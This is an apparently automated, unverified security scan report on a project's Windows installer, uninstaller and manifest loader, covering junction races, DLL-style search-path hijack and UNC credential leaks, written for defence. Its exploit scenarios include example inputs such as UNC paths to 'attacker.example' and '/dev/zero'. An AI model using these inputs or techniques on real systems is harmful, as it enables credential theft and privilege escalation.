# Scan candidates, group g4-windows: Windows installer, uninstaller and Windows-only paths

Unverified output of the Claude Security plugin scan of commit `dfcee63` (6 Dec 2026). Every statement here is a
claim to check against the code, not a fact. Line numbers refer to `dfcee63`.

## C24: On Windows, an update gives the service account read access to any file named in its own config

- Location: `scripts/install.ps1:644` (Grant-NodeKeyRead)
- Scan severity / confidence: MEDIUM / HIGH (unverified); CWE-73; reports merged: 1
- Preconditions:
  - The attacker controls a CSR virtual service account
  - An administrator runs the installer again, which is the documented way to update on Windows
  - The administrator may change the target file's permissions
- Impact: A compromised low-privilege service account can read a file that only administrators or other users should read. Stolen keys or passwords may give access to other accounts or systems. The grant stays after the update.

Rationale: Source: `node.p2p_key_file` in a config file that the service's virtual account can change, because the installer gives that account full control of the data root. The sink is the elevated `icacls /grant` on that path. Before it runs, the installer checks only that the file exists (`Test-Path -PathType Leaf`). It does not check the location, size or content, or ask for confirmation. The data-root trust check deliberately accepts the service accounts, so it does not detect this change. The identity check cannot reject the path, because `csr check` without `--check-key` reports `not_read`. The service account keeps SeChangeNotifyPrivilege, which lets it pass through parent folders without access to them. Running the installer again is the documented update method on Windows. Nothing was run on Windows.

Exploit scenario: An attacker who controls NT SERVICE\CSR-testnet changes `p2p_key_file` in csr-testnet.toml to an administrator's private key or another restricted file. The administrator later downloads a new version and runs install.cmd, as the update instructions say. The elevated installer gives the service account read access to that file, and the attacker reads it when the service starts.

Evidence (as the scan quoted it, line numbers may have moved):

    install.ps1:613-615 Restrict-DataRoot gives NT SERVICE\CSR-<net> (OI)(CI)F on the data root, which holds the config
    install.ps1:501 Get-DataRootProblems accepts NT SERVICE\CSR-* entries
    install.ps1:636-640 Get-NodeKeyPath reads node.p2p_key_file from that config
    install.ps1:664-667 a configured path is the only candidate
    install.ps1:474 Get-IdentityState runs `check` without --check-key, so the state is not_read and the path is kept
    install.ps1:933-936 if the file exists: Grant-NodeKeyRead $net $key
    install.ps1:644 icacls.exe $Key /grant "NT SERVICE\CSR-${Net}:(R)"

Snippet:

        $null = & icacls.exe $Key /grant "NT SERVICE\CSR-${Net}:(R)" 2>&1

Scan recommendation: Do not grant access to a path only because the service's config names it. Use a path from the installer's own node search or one the administrator confirms, resolve links, and require a CKB `network\secret_key` file of the expected size that matches the node ID. Grant access only after this check. Consider keeping the approved path in a file that the service account cannot change.

## C43: The elevated uninstaller changes to the user's TEMP folder and runs powershell by its bare name, so a planted file there runs as Administrator

- Location: `scripts/uninstall.cmd:17` (uninstall.cmd (main script))
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-427; reports merged: 1
- Preconditions:
  - The attacker can write to the TEMP folder that the elevated process uses, for example with unelevated code running as the same administrator user
  - An administrator runs uninstall.cmd and accepts the UAC prompt
  - NoDefaultCurrentDirectoryInExePath is not set (the Windows default)
- Impact: Code runs with full Administrator rights (or as SYSTEM if a deployment tool runs the script), from a process that had only normal user rights.

Rationale: The untrusted source is the %TEMP% folder, which unelevated processes of the same user can write. The sink is the bare command name `powershell`, which the elevated cmd.exe looks up in the current folder before PATH. Two points cannot be settled by reading the repository. The first is cmd.exe's search order: the current folder comes first unless NoDefaultCurrentDirectoryInExePath is set, and no script in the repository sets it. The second is whether the operator treats UAC as a boundary. I checked that line 16 runs in the elevated branch, immediately before line 17, and that nothing gives a full path to powershell. With a split-token administrator account, the elevated process uses the same TEMP folder as the unelevated one. If the script is run as SYSTEM, TEMP is normally C:\Windows\Temp, where other local users can create files.

Exploit scenario: Malware that runs unelevated as the operator writes powershell.exe or powershell.cmd to %TEMP% and waits. The operator double-clicks C:\Program Files\csr\uninstall.cmd and accepts the UAC prompt for that script, which is in a protected folder. The elevated cmd.exe changes to %TEMP% and starts the planted file with full Administrator rights.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/uninstall.cmd:8-12 the script relaunches itself with Administrator rights; scripts/uninstall.cmd:16 the elevated instance runs cd /d "%TEMP%"; scripts/uninstall.cmd:17 it runs powershell without a path, so a powershell.com, .exe, .bat or .cmd file in TEMP is found first

Snippet:

    powershell -NoProfile -ExecutionPolicy Bypass -File "%CSR_PS%" %CSR_ARG% & echo. & pause & exit /b

Scan recommendation: Start "%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe" by its full path, and change to a protected folder such as "%SystemRoot%" instead of %TEMP%. Use full paths for the other programs in both .cmd files too.

## C44: -RepairDataRoot recursively changes owner and permissions in an untrusted folder before it rejects links, so a local user's junction resets permissions outside it

- Location: `scripts/install.ps1:553` (Initialize-DataRoot)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-59; reports merged: 1
- Preconditions:
  - The attacker has a standard account on the PC and creates the data root before CSR does
  - The operator runs the installer with -RepairDataRoot (the installer's own message suggests it) despite the link in the problem list
  - icacls without /L acts on a junction's target
- Impact: A local user can have an administrator change the owner and weaken the permissions of a protected folder outside the CSR data root. That can expose its contents or break programs that depend on those permissions.

Rationale: The untrusted source is a C:\ProgramData\csr folder that any standard user can create before CSR is installed, with a junction inside. The sinks are the elevated `icacls /setowner /T` at line 549 and `icacls "$Data\*" /reset /T` at line 553, neither of which uses /L. Before them, the repair path stops only when $Data itself is a link. The first scan lists links below it but does not block on them, and the scan that stops for them runs only after both commands. Reading the repository cannot show how icacls treats junctions. Windows documents /L as the option that acts on a link instead of its target, so a junction matched by `$Data\*` should have its target changed. I did not run anything to confirm this, or how far /T goes below the target. The default C:\ProgramData permissions that let standard users create folders there are also a Windows default, not something the repository sets.

Exploit scenario: Before CSR is installed, a standard user creates C:\ProgramData\csr with a junction inside it to C:\Users\Admin. The installer says the folder is not trusted and tells the operator to check who created it and run again with -RepairDataRoot. When the operator does, the elevated icacls commands change the owner of the junction's target and replace its protected permissions with those inherited from C:\Users, which by default give ordinary users read access. The script then reports the link and stops, but the permissions have already changed. The attacker reads the administrator's profile, which can include SSH keys, browser data and Neuron wallet files.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:536 the existing folder is scanned, and links below it are only added to the problem list (scripts/install.ps1:509-510); scripts/install.ps1:541 with -RepairDataRoot the script continues; scripts/install.ps1:546 only $Data itself is checked for being a link; scripts/install.ps1:549 owner is changed recursively; scripts/install.ps1:553 permissions are reset recursively; scripts/install.ps1:555-558 links below the folder stop the script only now; scripts/install.ps1:565 TRUST is asked for after all of these changes

Snippet:

            $null = & icacls.exe "$Data\*" /reset /T /C 2>&1

Scan recommendation: Before any change, refuse to repair while there is a link anywhere below the folder, and treat a listing error as a failure. Close the top folder to other users without recursing, scan for links again, and only then change its contents with code that never follows links. Moving the untrusted folder aside and creating a new one is safer still.

## C45: A Windows update checks the data root for links while the CSR service still runs, then resets permissions recursively without checking again

- Location: `scripts/install.ps1:619` (Restrict-DataRoot)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-367; reports merged: 1
- Preconditions:
  - The attacker runs code as a CSR service account
  - An administrator runs the installer again, which is the documented way to update
  - The junction is created after the link scan and before the service stops
  - icacls without /L acts on a junction's target
- Impact: A compromised service account, meant to reach only the CSR data and one key file, can have an administrator weaken the permissions of protected folders elsewhere on the PC. This can expose other users' files, such as the wallet files that CSR says it never touches.

Rationale: The untrusted source is the running service account, which has full control of the data root. The sink is the elevated recursive `icacls "$Data\*" /reset /T` in Restrict-DataRoot, followed by `/remove:g ... /T` at line 621. The link scan happens at the start of Install-Csr. The services are stopped later, in Install-Files, after node discovery, RPC calls and possible prompts, and nothing scans again after that. Reading the repository cannot show how icacls treats junctions. Windows documents /L as the option that acts on a link instead of its target, and the script does not use it, but I did not run anything to confirm the behaviour or how far /T goes below the target. The attacker must already run code as the service account; the security model describes that account as restricted.

Exploit scenario: An attacker runs code as NT SERVICE\CSR-testnet, for example through a flaw in the runner. During an update, they wait until the installer's link scan has passed and create a junction in C:\ProgramData\csr to a protected folder such as C:\Users\Admin; creating a junction needs no special privilege. The installer stops the service but leaves the junction. Its icacls reset, running as Administrator, replaces the target's protected permissions with inherited ones, and ordinary accounts, including the service account, can then read the folder.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:614 the service accounts get (OI)(CI)F on the data root; scripts/install.ps1:875 the update starts with Initialize-DataRoot, whose only link scan is at scripts/install.ps1:509 and 536; scripts/install.ps1:879-900 node discovery, possible prompts and RPC checks run while the service is still running; scripts/install.ps1:581 the services are stopped only in Install-Files, called at scripts/install.ps1:902; scripts/install.ps1:932 Restrict-DataRoot is called with no new scan; scripts/install.ps1:619 the recursive permission reset

Snippet:

            $null = & icacls.exe "$Data\*" /reset /T /C 2>&1

Scan recommendation: Stop the services, and check that no process of their accounts remains, before checking the data root. Scan for links again immediately before every recursive change, and make that change with code that never follows links.

## C46: On a first install the Windows data root is briefly open to every local user, and files planted in that time are trusted

- Location: `scripts/install.ps1:520` (Initialize-DataRoot)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-276; reports merged: 1
- Preconditions:
  - The attacker has a standard account on the PC and a program running during the first install
  - C:\ProgramData\csr does not exist yet
  - The attacker's program writes its files before the second icacls command finishes
- Impact: A local user can choose the runner's wallet key or the dashboard password. That lets them take funds sent to the runner wallet, control the dashboard and use the runner's identity.

Rationale: The untrusted source is any local user. The sink is New-Item, which creates C:\ProgramData\csr with permissions inherited from C:\ProgramData; by default these let standard users create files and folders inside it. Two separate icacls processes run before inheritance is removed. The check that follows reads only the folder's own permissions, not its contents or their owners, and this branch returns without the link scan used for an existing folder. A config or runner key that is already present is kept and used. The default C:\ProgramData permissions, and whether an attacker wins the race in practice, cannot be settled by reading the repository; I did not run anything to test them. I checked that the later permission reset does not change the owners of files and folders, and that loading keys has no owner or permission check on Windows.

Exploit scenario: A standard user's program watches C:\ProgramData for the csr folder. When it appears, the program creates csr\testnet\keys\service.key with a key it knows, or csr\csr-testnet.toml with a dashboard password hash it knows. The installer locks the folder, reports that only Administrators have access, and carries on. With the planted key, the runner wallet uses a key that the attacker knows, so they can spend anything later sent to it. With the planted config, the installer says the password is already set, and the attacker can log in to the local dashboard. The attacker also still owns the planted items and can change their permissions again after the installer resets them.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:519-520 the missing folder is created with inherited permissions; scripts/install.ps1:521 the first icacls process changes only the owner; scripts/install.ps1:523 the second one removes inheritance; scripts/install.ps1:526-534 only the folder's own entries are checked, then the function returns; scripts/install.ps1:409-412 an existing config is kept; scripts/install.ps1:808 an existing password hash skips the password prompt; scripts/install.ps1:619 the later reset does not change owners; runner/src/identity.rs:68-80 an existing service.key is loaded, and its permission check is for Unix only

Snippet:

            New-Item -ItemType Directory -Force -Path $Data | Out-Null

Scan recommendation: Create the folder with its final protected permissions in one step, by passing a DirectorySecurity object to the create call, and fail if the folder already exists. Then check that it is empty, and has the right owner and permissions, before using it. As a further safeguard, check the owner and permissions of existing keys and configs on Windows.

## C49: The elevated installer opens a UNC path from any user's ckb.exe command line, exposing the administrator's NTLM response

- Location: `scripts/install.ps1:177` (Get-RunningNodeDirs)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-73; reports merged: 1
- Preconditions:
  - The attacker can run a process on the PC as a standard user
  - An administrator runs the installer while that process is running
  - Outbound NTLM over SMB or WebDAV is allowed
  - The captured response can be cracked or relayed
- Impact: A standard local user can obtain an NTLMv2 response for the administrator account. If it can be cracked or relayed, the attacker can act as that administrator on this PC or on other systems that accept the account.

Rationale: The source is the -C argument of every process named ckb.exe, whichever user started it. The sink is an elevated Test-Path on that string, which makes Windows connect and authenticate to the server when the string is a UNC path. I checked the parser, the light-client filter and the callers: nothing checks the process owner or refuses UNC paths. I could not run Windows. Whether NTLM is sent depends on the machine's SMB or WebDAV policy, which the repository does not change, and what the attacker can do with the response depends on the password and on relay protections.

Exploit scenario: A standard local user starts a harmless program renamed to ckb.exe with the arguments `run -C \\attacker-host\share` and leaves it running. When an administrator runs install.cmd to install or update CSR, the installer probes that path. Windows authenticates to the attacker's server as the administrator, and the attacker captures the NTLMv2 response to crack offline or relay.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:170 lists every ckb.exe process on the PC -> scripts/install.ps1:175 takes its command line -> scripts/install.ps1:154-158 extracts the -C value and accepts a UNC path -> scripts/install.ps1:177 Test-Path opens it as the administrator -> scripts/install.ps1:877 this is called before any question is asked -> scripts/install.ps1:281 and scripts/install.ps1:189 a folder that exists is also read and searched recursively

Snippet:

            if ($d -and -not (Test-LightClientPath $d) -and (Test-Path -LiteralPath $d -PathType Container)) { $dirs += $d }

Scan recommendation: Before any file-system access, accept only paths on local fixed drives and refuse UNC, device and mapped-drive paths. Also ignore ckb.exe processes whose owner is not the installing user or an account the operator confirms.

## C50: -RepairDataRoot ignores failures on subfolders and rechecks only the top folder, so a local user can keep access to a folder that will hold runner keys

- Location: `scripts/install.ps1:555` (Initialize-DataRoot)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-732; reports merged: 1
- Preconditions:
  - The attacker has a standard account and creates the data folder before the first install
  - The administrator chooses -RepairDataRoot and types TRUST
  - icacls cannot change the owner or ACL of the protected subfolders
- Impact: The local user can read the runner's signing key, which also controls the runner wallet. They can spend the wallet's funds, impersonate the runner and change its data.

Rationale: The source is a data folder that a local user created before the first install, including the owners and ACLs of its subfolders. The recursive owner change and ACL reset use /C, and their results are ignored. The check that then declares the folder trusted reads the owner and ACL of the top folder only, and looks below it only for links. The later Restrict-DataRoot step also ignores the result of its recursive reset and reads back only the top folder. I could not run icacls. Microsoft documents that /setowner does not force a change of ownership, so a subfolder that gives Administrators neither WRITE_OWNER nor WRITE_DAC should keep its owner and ACL. If icacls uses a privilege that overrides this, the repair would succeed.

Exploit scenario: Before the first install, a standard user creates C:\ProgramData\csr\testnet\keys. They protect the ACLs of testnet and keys so that everyone, including Administrators and the service account, can create and modify files but cannot change the owner or the ACL. Only the attacker keeps full control. They leave the top folder repairable. The administrator uses -RepairDataRoot, sees no key files and types TRUST. The service then creates service.key in the attacker's folder, where it inherits an ACL that lets the attacker read it.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:519 a local user has already created %ProgramData%\csr -> scripts/install.ps1:541 the administrator uses -RepairDataRoot -> scripts/install.ps1:549 the recursive owner change ignores errors -> scripts/install.ps1:553 the recursive reset ignores errors -> scripts/install.ps1:489-511 the check reads the owner and ACL of the top folder only, plus links below it -> scripts/install.ps1:555 that check decides the folder is repaired -> scripts/install.ps1:619-624 the final step ignores errors below the top folder and reads back only that folder -> runner/src/identity.rs:145-154 the runner creates service.key and storage.key under <network>\keys -> runner/src/identity.rs:46-49 it sets no file permissions on Windows, so they inherit the folder's ACL

Snippet:

        $left = @(Get-DataRootProblems)

Scan recommendation: Stop if any recursive owner change or ACL reset fails. After the repair, check the owner and full ACL of every file and folder, and stop if any cannot be read. A safer choice is to move the untrusted folder aside, create a new one with a closed ACL and copy in only files the operator has reviewed. Make the same full check in Restrict-DataRoot.

## C51: The -RepairDataRoot TRUST prompt leaves out config files, so a local user's planted config and dashboard password are kept

- Location: `scripts/install.ps1:562` (Initialize-DataRoot)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-357; reports merged: 1
- Preconditions:
  - The attacker has a standard account and creates the data folder before the first install
  - The administrator chooses -RepairDataRoot and types TRUST without opening the config
  - For theft, the runner wallet later holds funds
- Impact: The local user gets full operator access to the dashboard. They can send the wallet's funds, change the sweep address and other settings, and approve services. The planted config can also set other values, such as the monitor and the dashboard's listen address.

Rationale: The source is a csr-<network>.toml that a local user planted before the first install. The prompt asks the administrator to trust "these files" but lists only names matching key, secret, wallet or .pem, so this config is never shown and the list can read "(none)". The installer then keeps the config, including its password_hash. I followed the hash through the install, and no later step resets it or asks about it. The only sign is the line "dashboard password already set". The open question is whether an administrator would look at the config anyway, since the earlier error tells them to check who created the folder.

Exploit scenario: Before the first install, a standard user creates C:\ProgramData\csr with a valid csr-testnet.toml holding the hash of a password they know. The installer refuses the folder, so the administrator runs it with -RepairDataRoot. They see "Key files found in the data folder: (none)" and type TRUST. The service starts with the planted password, and the attacker logs in to the dashboard on 127.0.0.1 and sends the wallet's funds to their own address.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:519 a local user has already created %ProgramData%\csr -> scripts/install.ps1:541 the administrator uses -RepairDataRoot -> scripts/install.ps1:553 the repair resets permissions but keeps file contents -> scripts/install.ps1:562 the list leaves out csr-<network>.toml -> scripts/install.ps1:565 the administrator types TRUST -> scripts/install.ps1:409-412 the planted config is kept and only rpc_url changes -> scripts/install.ps1:808 its password_hash is kept and no new password is requested -> scripts/install.ps1:940 the service starts with it -> runner/src/web/operator.rs:100 sending funds accepts that password

Snippet:

            Where-Object { $_.Name -match '(key|secret|wallet|\.pem$)' })

Scan recommendation: List every file before asking for TRUST, and show security settings in existing configs, including the password hash, listen addresses, monitors, sweep address, approved services and key path. During a repair, move old configs aside and write new ones, or at least clear password_hash and require a new password.

## C54: The Windows installer trusts an existing data folder after checking only the top folder's owner and permissions, so it accepts keys and config that another local user owns

- Location: `scripts/install.ps1:489` (Get-DataRootProblems)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-283; reports merged: 1
- Preconditions:
  - The attacker has a standard account on the same Windows PC
  - The attacker gets files or folders under %ProgramData%\csr while the top folder looks trusted: by moving in a prepared folder owned by SYSTEM or Administrators before the first install, or by adding files while an older installer had the folder open
  - An administrator runs the installer or an update without noticing the planted content
- Impact: The local user knows or chooses the runner's service key, which is also its wallet key, and its storage key. They can spend the wallet's CKB, sign as the runner and read stored service data. If they own the config, they can set the dashboard password, sweep address, approved services and monitor. Their ownership also survives later updates, because each one repeats the same check.

Rationale: Untrusted source: files and folders that another local Windows user put below %ProgramData%\csr. Dangerous sink: the trust decision in Get-DataRootProblems. It reads the owner and ACL of $Data only and checks everything below only for links, so the elevated installer and the service then use those files as the runner's keys and config. Nothing later closes the gap. `icacls /reset` in Restrict-DataRoot changes permissions but not owners, its exit code is ignored, and the read-back covers only the top folder. The runner's key mode check is compiled for Unix only, and no check of key file ownership exists on any platform. A file's owner can always change its permissions unless an OWNER RIGHTS entry limits this, and the script sets no such entry. The git history shows one way to get this state: v0.5.2 to v0.6.1 created the folder with inherited permissions, started csr.exe, and only then restricted the top folder. No release from v0.5.2 to v0.7.0 set or checked an owner, and upgrades from 0.5/0.6 are supported. Open point: there was no Windows machine to test on. How a local user gets untrusted content under a trusted-looking top folder depends on Windows behaviour that the repository cannot show: the default %ProgramData% ACL lets Users add entries, a same-volume move keeps the owner and ACL, and a user has full control over some SYSTEM-owned or Administrators-owned folders, for example in their own profile.

Exploit scenario: Before CSR is installed, a standard user on the PC takes a folder that they fully control but that SYSTEM or Administrators own. They put testnet\keys\service.key and storage.key with known values in it, and optionally a csr-testnet.toml with their own password hash and sweep address. They move the folder to C:\ProgramData\csr and leave only Administrators and SYSTEM on the top folder's ACL. They could also have added these files while a 0.5/0.6 installer had the folder open. When the administrator runs install.cmd, the installer prints 'is trusted', and the service uses the attacker's keys. A less visible option is to plant only csr-testnet.toml.tmp. The password step then turns that file into the live config. The attacker still owns it after the reset, can give themselves write access again, and can replace the dashboard password hash.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:875 Install-Csr runs elevated and calls Initialize-DataRoot first
    scripts/install.ps1:536-537 an existing folder is accepted as trusted when Get-DataRootProblems returns nothing
    scripts/install.ps1:489-491 the ACL and owner are read for $Data only
    scripts/install.ps1:496-505 the write-access check covers only the entries of $Data
    scripts/install.ps1:509 items below $Data are checked only for ReparsePoint, never for owner or ACL
    scripts/install.ps1:409-411 an existing csr-<net>.toml is kept, and only rpc_url is changed
    scripts/install.ps1:808 an existing password_hash is kept as 'already set'
    scripts/install.ps1:927 the elevated password step runs before the permissions are reset (line 932)
    runner/src/password.rs:171 set-password saves through Config::update_file
    runner/src/config.rs:440-449 save opens an existing <config>.tmp with create+truncate and renames it over the config, so the .tmp file's owner becomes the config's owner
    scripts/install.ps1:619 icacls /reset replaces ACLs but not owners, and its result is discarded
    scripts/install.ps1:624 the read-back checks only $Data
    runner/src/identity.rs:151-154 service.key and storage.key are loaded from <data root>\<net>\keys
    runner/src/identity.rs:68-80 an existing key file is used as it is; the mode check at line 69 is cfg(unix)
    runner/src/web/auth.rs:557-577 the running service takes a changed password hash from the config file
    scripts/install.ps1:555 the same top-folder check confirms -RepairDataRoot after recursive icacls calls with /C; the results of the setowner call (line 549) and the reset call (line 553) are ignored
    v0.6.1:scripts/install.ps1:444-445 the older release created $Data with inherited permissions and then started csr.exe
    v0.6.1:scripts/install.ps1:454 and :638 only afterwards did it restrict the top folder, without resetting children or owners

Snippet:

            $acl = Get-Acl -LiteralPath $Data

Scan recommendation: Check the owner and ACL of every file and folder below the data root, not just the top folder. Accept only Administrators, SYSTEM and the CSR service accounts as owners. Treat any other allow entry, and any item that cannot be read, as a problem. Run this full check before the first use of the data root, after -RepairDataRoot, and again after the services have stopped. In Restrict-DataRoot, also set the owner recursively without following links, check the exit codes, and read back every item. In the runner on Windows, refuse key and config files with an unexpected owner, and create the config's temporary file with create_new after removing a leftover one.

## C64: The data folder's link check skips subfolders it cannot list, so a hidden junction passes and the elevated recursive permission reset can reach outside the folder

- Location: `scripts/install.ps1:509` (Get-DataRootProblems)
- Scan severity / confidence: MEDIUM / LOW (unverified); CWE-1386; reports merged: 1
- Preconditions:
  - The attacker controls the permissions of a folder below the data root, for example by taking over the CSR service account
  - An administrator runs an update or reinstall afterwards
  - icacls /T resets a folder before listing its contents and follows junctions (not confirmed)
- Impact: If icacls behaves as described, an attacker limited to the CSR service account could change permissions on files outside the data root with administrator rights. They could gain full control of a protected folder and use it to raise their privileges, or break access to it. If icacls does not follow junctions, the check still reports a folder with a hidden link as trusted.

Rationale: Untrusted source: a folder below the data root whose permissions are controlled by a lower-privileged account, such as the CSR service account, which has full control there. Dangerous sink: the elevated `icacls /reset /T` in Restrict-DataRoot, which relies on this link check. Get-ChildItem runs with -ErrorAction SilentlyContinue, so a subfolder that Administrators cannot list is skipped without reporting a problem, and junctions inside it are missed. By contrast, the ACL read above it reports its errors as problems (lines 506-508). The link can be planted before the installer starts, so the attacker needs no race and no running service. Open point: this could not be tested on Windows. Still unconfirmed are whether icacls /T follows a junction and whether it resets a folder's permissions before listing its contents. The attack needs both. The code passes no option to act on links themselves (/L), and no later check looks for links.

Exploit scenario: An attacker who has taken over the CSR service account creates %ProgramData%\csr\testnet\x and puts a junction in it that points to a protected folder. On x, they let Administrators read and change permissions, but not list the contents. When the administrator installs the next version, the link check cannot list x, suppresses the error and reports the data root as trusted. Restrict-DataRoot then resets x to the data root's permissions, so x can be listed. If icacls follows the junction, it resets the permissions in the target folder too. The target can then inherit the data root's entries, including the service account's full control.

Evidence (as the scan quoted it, line numbers may have moved):

    scripts/install.ps1:614-615 each CSR service account gets inheritable full control of the data root, so it can create folders and set their permissions
    scripts/install.ps1:875 a later elevated update calls Initialize-DataRoot
    scripts/install.ps1:536-537 the folder is trusted when Get-DataRootProblems returns nothing
    scripts/install.ps1:509 listing errors are suppressed, so links in unlistable subfolders are not reported
    scripts/install.ps1:506-508 an ACL read error, in contrast, is reported as a problem
    scripts/install.ps1:932 the same elevated run calls Restrict-DataRoot
    scripts/install.ps1:619 icacls "$Data\*" /reset /T /C runs recursively without /L and ignores the result
    scripts/install.ps1:621 a second recursive icacls call, /remove:g with /T, also runs
    scripts/install.ps1:624 the read-back checks only the top folder's ACL

Snippet:

        foreach ($l in @(Get-ChildItem -LiteralPath $Data -Recurse -Force -Attributes ReparsePoint -ErrorAction SilentlyContinue)) {

Scan recommendation: Make the link check fail closed: collect listing errors, for example with -ErrorVariable, and treat each one as a problem. Walk the tree without following links. Run the check again after the services have stopped and just before the permission reset. Reset permissions one item at a time with a method that does not follow links, instead of using icacls /T on a tree that another account can write to.

## C152: The elevated Windows installer opens a key path from the service-writable config without requiring a local path, which can expose the administrator's network credentials

- Location: `scripts/install.ps1:683` (Set-Identity)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-73; reports merged: 1
- Preconditions:
  - The service account is compromised
  - An administrator runs the installer again
  - Windows policy and the network allow outgoing authentication to that location
- Impact: Windows can start network authentication as the administrator who runs the installer. This can expose an authentication response from an account with more rights than the service.

Rationale: The service account can change `p2p_key_file`, and Set-Identity passes that value to Test-Path as Administrator without rejecting network paths. This crosses the boundary between service and administrator that 279580d introduced. Whether Windows sends credentials depends on its network policy; this was not tested.

Exploit scenario: A compromised service changes its key setting to a network location. A later update accesses that location as the administrator.

Evidence (as the scan quoted it, line numbers may have moved):

    install.ps1:614 service accounts get (OI)(CI)F on the data root
    install.ps1:664 $configured = Get-TomlValue ... 'p2p_key_file'
    install.ps1:667 $cands = @($configured.Replace('\\', '\'))
    install.ps1:683 Test-Path -LiteralPath $k -PathType Leaf

Snippet:

            if (-not (Test-Path -LiteralPath $k -PathType Leaf)) { Write-Warn "$k : not a file"; continue }

Scan recommendation: Do not use the service-writable value in elevated code. Keep the approved key path in a file that only administrators can write to. Before any file access, require a local drive path and reject network and device paths. Check again for links and mapped drives that lead to network locations.

## C35: On Windows, run-local opens UNC paths from a third-party manifest before the folder check, which can leak the user's NetNTLM credentials

- Location: `runner/src/runtime/manifest.rs:117` (FileRules::read)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-73; reports merged: 1
- Preconditions:
  - Windows
  - The victim runs `csr service run-local` on the attacker's manifest, on a network where the runtime is not locked (testnet)
  - Outbound SMB or WebDAV to the attacker's host is possible
- Impact: The author of a manifest gets an authentication response for the Windows account running the command, which may be an Administrator. It can be cracked offline or relayed. The manifest can also trigger outbound network access that run-local is not meant to allow.

Rationale: Source: `elf` or `data_cells` in a manifest written by a third party. Sink: canonicalize(), which opens the path to resolve it, before any folder rule is applied. On Windows, a path such as \\host\share\x counts as absolute and is passed through unchanged. Opening it makes Windows connect to that host over SMB and authenticate as the current user. I searched the runner for UNC or prefix checks and found none. I did not run this on Windows. The authentication step rests on standard Windows behaviour and on outbound SMB (or WebDAV) being allowed.

Exploit scenario: A third-party service package contains `data_cells = ['\\attacker.example\s\x']`. A Windows user runs `csr service run-local --manifest pkg\m.toml --payload 0x`, relying on the rule that only files in the manifest folder are read. canonicalize() contacts the attacker's SMB server and sends a NetNTLMv2 response. Only then does the command fail, either as unreadable or as outside the folder. The attacker cracks or relays the response.

Evidence (as the scan quoted it, line numbers may have moved):

    manifest.rs:182-189: resolve() returns absolute paths unchanged (p.is_absolute() => p.to_path_buf())
    manifest.rs:117: let real = path.canonicalize()...   // accesses the path
    manifest.rs:118-125: the refused and allowed-folder checks run only afterwards
    service.rs:152: Manifest::load(a.manifest)?.read_files_checked(&rules)?

Snippet:

    let real = path.canonicalize().map_err(|e| format!("cannot read {show}: {e}"))?;

Scan recommendation: Before touching the file system, reject UNC, device and other non-local path prefixes. Check lexically that the joined path is inside an allowed folder, and only then canonicalize it and repeat the check. Reject absolute paths unless they are under --allow-dir.

## C36: `csr service add-local` opens any path in a third-party manifest, including UNC paths, with no path, type or size checks

- Location: `runner/src/runtime/manifest.rs:212` (Manifest::read_files)
- Scan severity / confidence: MEDIUM / MEDIUM (unverified); CWE-73; reports merged: 1
- Preconditions:
  - The victim runs `csr service add-local` on the attacker's manifest
  - For the credential leak: Windows with outbound SMB or WebDAV allowed
- Impact: On Windows, the manifest author can get a crackable or relayable credential response for the operator's account. On Unix, the host shared with the node and the runner can run out of memory.

Rationale: Source: `elf` and `data_cells` in a manifest file that may come from a third party. Sink: std::fs::read with no rules. add_local is the only production caller, and main.rs is its only caller, so this can be reached only from the CLI, not the dashboard. On Windows a UNC path makes the system authenticate to the named host as the user. On Unix, a device such as /dev/zero is read without limit. I did not run this on Windows. The credential effect depends on standard SMB behaviour and outbound access.

Exploit scenario: An operator registers a third-party service with `csr service add-local --manifest m.toml`. On Windows, `elf = '\\attacker.example\s\x'` sends the operator's NetNTLMv2 response to the attacker. On Linux, `elf = "/dev/zero"` grows memory until it runs out on the machine that also runs the CKB node.

Evidence (as the scan quoted it, line numbers may have moved):

    registry.rs:53-56: add_local -> Manifest::load(manifest)? ... m.read_files()?
    main.rs:1152-1153: ServiceAction::AddLocal => registry::add_local(&db, manifest)
    manifest.rs:182-189: absolute paths are kept unchanged
    manifest.rs:211-213: std::fs::read(p), without FileRules or MAX_FILE_BYTES

Snippet:

    let read = |p: &Path| std::fs::read(p).map_err(|e| format!("cannot read {}: {e}", p.display()));

Scan recommendation: Use FileRules for add-local too, with --allow-dir for the repository's own manifests. At minimum, reject UNC and device paths before opening them, require regular files and apply MAX_FILE_BYTES.

## L4: review lead

- Location: `scripts/install.ps1:462`
- Noted as a possible flaw; never followed up (second highest priority).

## L13: review lead

- Location: `scripts/install.ps1, scripts/install.cmd, scripts/uninstall.ps1, scripts/uninstall.cmd, runner/src/winservice.rs`
- Windows installer and service: the scan read these files, but a safety check stopped the report, so there is NO conclusion. Review them as an attacker who is another local user or controls the service account.
